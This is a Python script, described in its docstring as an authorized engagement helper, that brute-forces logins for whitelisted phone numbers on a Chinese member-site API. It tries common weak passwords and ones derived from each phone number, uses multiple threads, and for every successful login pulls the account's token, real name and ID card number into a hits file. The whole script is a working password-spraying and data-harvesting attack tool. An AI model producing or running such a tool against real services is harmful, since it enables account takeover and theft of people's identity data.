#!/usr/bin/env python3
"""Authorized engagement helper: test a small password matrix against a
whitelist exposed by a Chinese member API. Handles UTF-8 BOM and reports
accounts by group_id/share_id. No target data is embedded.

Usage:
  python3 whitelist_login_matrix.py --base https://target:8088 --setting setting.json
  python3 whitelist_login_matrix.py --base https://target:8088 --setting setting.json \
      --passwords extra.txt --threads 8 --out hits.json
"""
import argparse
import concurrent.futures
import json
import sys
import threading

import requests

requests.packages.urllib3.disable_warnings()

DEFAULT_PASSWORDS = [
    "123456", "Aa123456", "aa123456", "12345678", "123123", "123321",
    "369369", "666666", "888888", "admin123", "admin888", "111111",
    "000000", "520520", "5201314", "qwe123", "abc123", "woaini1314",
]


def load_json(path):
    with open(path, "rb") as f:
        return json.loads(f.read().decode("utf-8-sig"))


def whitelist_from(doc):
    data = doc.get("data", doc) if isinstance(doc, dict) else {}
    raw = data.get("login_white_list") or data.get("white_list") or ""
    return [x.strip() for x in str(raw).split(",") if x.strip()]


def password_list(phone, extra):
    out = list(dict.fromkeys(DEFAULT_PASSWORDS + extra))
    for tail in (phone[-6:], phone[-8:], phone):
        if tail and tail not in out:
            out.append(tail)
    return out


def post_json(url, body, timeout=10):
    r = requests.post(url, json=body, verify=False, timeout=timeout)
    try:
        return r.status_code, json.loads(r.content.decode("utf-8-sig"))
    except Exception:
        return r.status_code, {"raw": r.text[:200]}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="API base, e.g. https://host:8088")
    ap.add_argument("--setting", required=True, help="JSON containing login_white_list")
    ap.add_argument("--site", default=None, help="site value; default: --base")
    ap.add_argument("--login-path", default="/api/index/login")
    ap.add_argument("--profile-path", default="/api/user/index")
    ap.add_argument("--passwords", default=None, help="extra password file, one per line")
    ap.add_argument("--threads", type=int, default=8)
    ap.add_argument("--out", default="whitelist_hits.json")
    args = ap.parse_args()

    base = args.base.rstrip("/")
    site = args.site or base
    doc = load_json(args.setting)
    phones = whitelist_from(doc)
    if not phones:
        print("no login_white_list found", file=sys.stderr)
        return 2

    extra = []
    if args.passwords:
        with open(args.passwords, encoding="utf-8", errors="ignore") as f:
            extra = [x.strip() for x in f if 6 <= len(x.strip()) <= 32]

    jobs = []
    for phone in phones:
        for pw in password_list(phone, extra):
            jobs.append((phone, pw))

    print(f"phones={len(phones)} attempts={len(jobs)} threads={args.threads}")
    lock = threading.Lock()
    hits = []

    def one(job):
        phone, pw = job
        try:
            status, body = post_json(base + args.login_path,
                                     {"phone": phone, "password": pw, "site": site})
            if body.get("code") != 1:
                return
            token = (body.get("data") or {}).get("token")
            if not token:
                return
            _, prof = post_json(base + args.profile_path,
                                {"token": token, "site": site})
            data = prof.get("data") or {}
            row = {
                "phone": phone, "password": pw, "token": token,
                "id": data.get("id"), "group_id": data.get("group_id"),
                "share_id": data.get("share_id"), "share_id2": data.get("share_id2"),
                "realname": data.get("realname"), "cardno": data.get("cardno"),
                "is_auth": data.get("is_auth"),
            }
            with lock:
                hits.append(row)
                print("HIT", phone, pw, "group=", row["group_id"],
                      "id=", row["id"], row["realname"], flush=True)
        except Exception:
            return

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as ex:
        list(ex.map(one, jobs))

    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(hits, f, ensure_ascii=False, indent=1)
    print(f"done hits={len(hits)} out={args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
